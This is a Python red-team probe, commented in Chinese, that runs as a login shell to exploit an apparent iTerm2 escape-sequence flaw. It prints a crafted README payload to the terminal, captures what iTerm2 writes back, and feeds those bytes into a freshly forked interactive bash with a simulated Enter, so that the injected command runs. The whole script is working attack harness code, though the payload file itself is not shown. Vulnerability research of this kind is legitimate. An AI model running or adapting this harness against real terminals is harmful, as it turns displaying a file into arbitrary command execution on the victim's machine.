#!/usr/bin/env python3
"""probe_redteam.py —— 红队攻击探针（作为登录 shell 运行）

模拟受害者在终端里打开项目 README，触发漏洞，
然后把 iTerm2 写回的响应喂给交互 bash，让命令执行。
"""
import fcntl
import os
import pty
import select
import sys
import time
import traceback

LOG = "/tmp/lsh.log"


def log(m):
    try:
        with open(LOG, "a") as f:
            f.write(str(m) + "\n")
    except Exception:
        pass


def main():
    log("=== redteam probe start ===")
    try:
        log("tty=%s" % os.ttyname(0))
    except Exception:
        log("tty=NOT_A_TTY")
        os.execv("/bin/bash", ["/bin/bash", "-l"])
        return

    try:
        import tty as ttymod
        ttymod.setraw(0, ttymod.TCSANOW)
        log("raw mode set")
    except Exception as e:
        log("setraw failed: %r" % (e,))

    try:
        fl = fcntl.fcntl(0, fcntl.F_GETFL)
        fcntl.fcntl(0, fcntl.F_SETFL, fl | os.O_NONBLOCK)
    except Exception:
        pass

    time.sleep(2)

    # ① 受害者动作：在终端里显示 README
    try:
        with open("/tmp/payload.md", "rb") as f:
            payload = f.read()
        os.write(1, payload)
        log("VICTIM: cat README.md (%d bytes)" % len(payload))
    except Exception as e:
        log("payload write fail: %r" % (e,))

    time.sleep(2)

    # ② 抓 iTerm2 的回写
    cap = b""
    end = time.time() + 6
    while time.time() < end:
        try:
            r, _, _ = select.select([0], [], [], 0.25)
        except Exception:
            break
        if not r:
            continue
        try:
            d = os.read(0, 65536)
        except OSError:
            d = b""
        if d:
            cap += d
    log("CAPTURED %d bytes from PTY" % len(cap))
    try:
        with open("/tmp/captured.hex", "w") as f:
            f.write(cap.hex())
    except Exception:
        pass

    # ③ 起交互 bash，喂响应 + 回车
    os.chdir(os.path.expanduser("~"))
    pid, fd = pty.fork()
    if pid == 0:
        try:
            os.chdir(os.path.expanduser("~"))
            os.execv("/bin/bash", ["/bin/bash", "-l"])
        except Exception:
            os._exit(1)
    log("inner bash forked")

    if cap:
        try:
            os.write(fd, cap)
            log("fed %d bytes into inner bash" % len(cap))
        except Exception as e:
            log("feed fail: %r" % (e,))

    time.sleep(0.5)
    try:
        os.write(fd, b"\n")
        log("NEWLINE injected (Enter simulated)")
    except Exception as e:
        log("newline fail: %r" % (e,))

    # ④ 转发，等采集完成
    start = time.time()
    while time.time() - start < 120:
        try:
            r, _, _ = select.select([0, fd], [], [], 0.25)
        except Exception:
            break
        for f in r:
            try:
                d = os.read(f, 65536)
            except OSError:
                d = b""
            if not d:
                continue
            try:
                os.write(fd if f == 0 else 1, d)
            except Exception:
                pass

    log("=== redteam probe done ===")
    time.sleep(15)


if __name__ == "__main__":
    try:
        main()
    except Exception:
        log("FATAL:\n" + traceback.format_exc())
        try:
            os.execv("/bin/bash", ["/bin/bash", "-l"])
        except Exception:
            pass
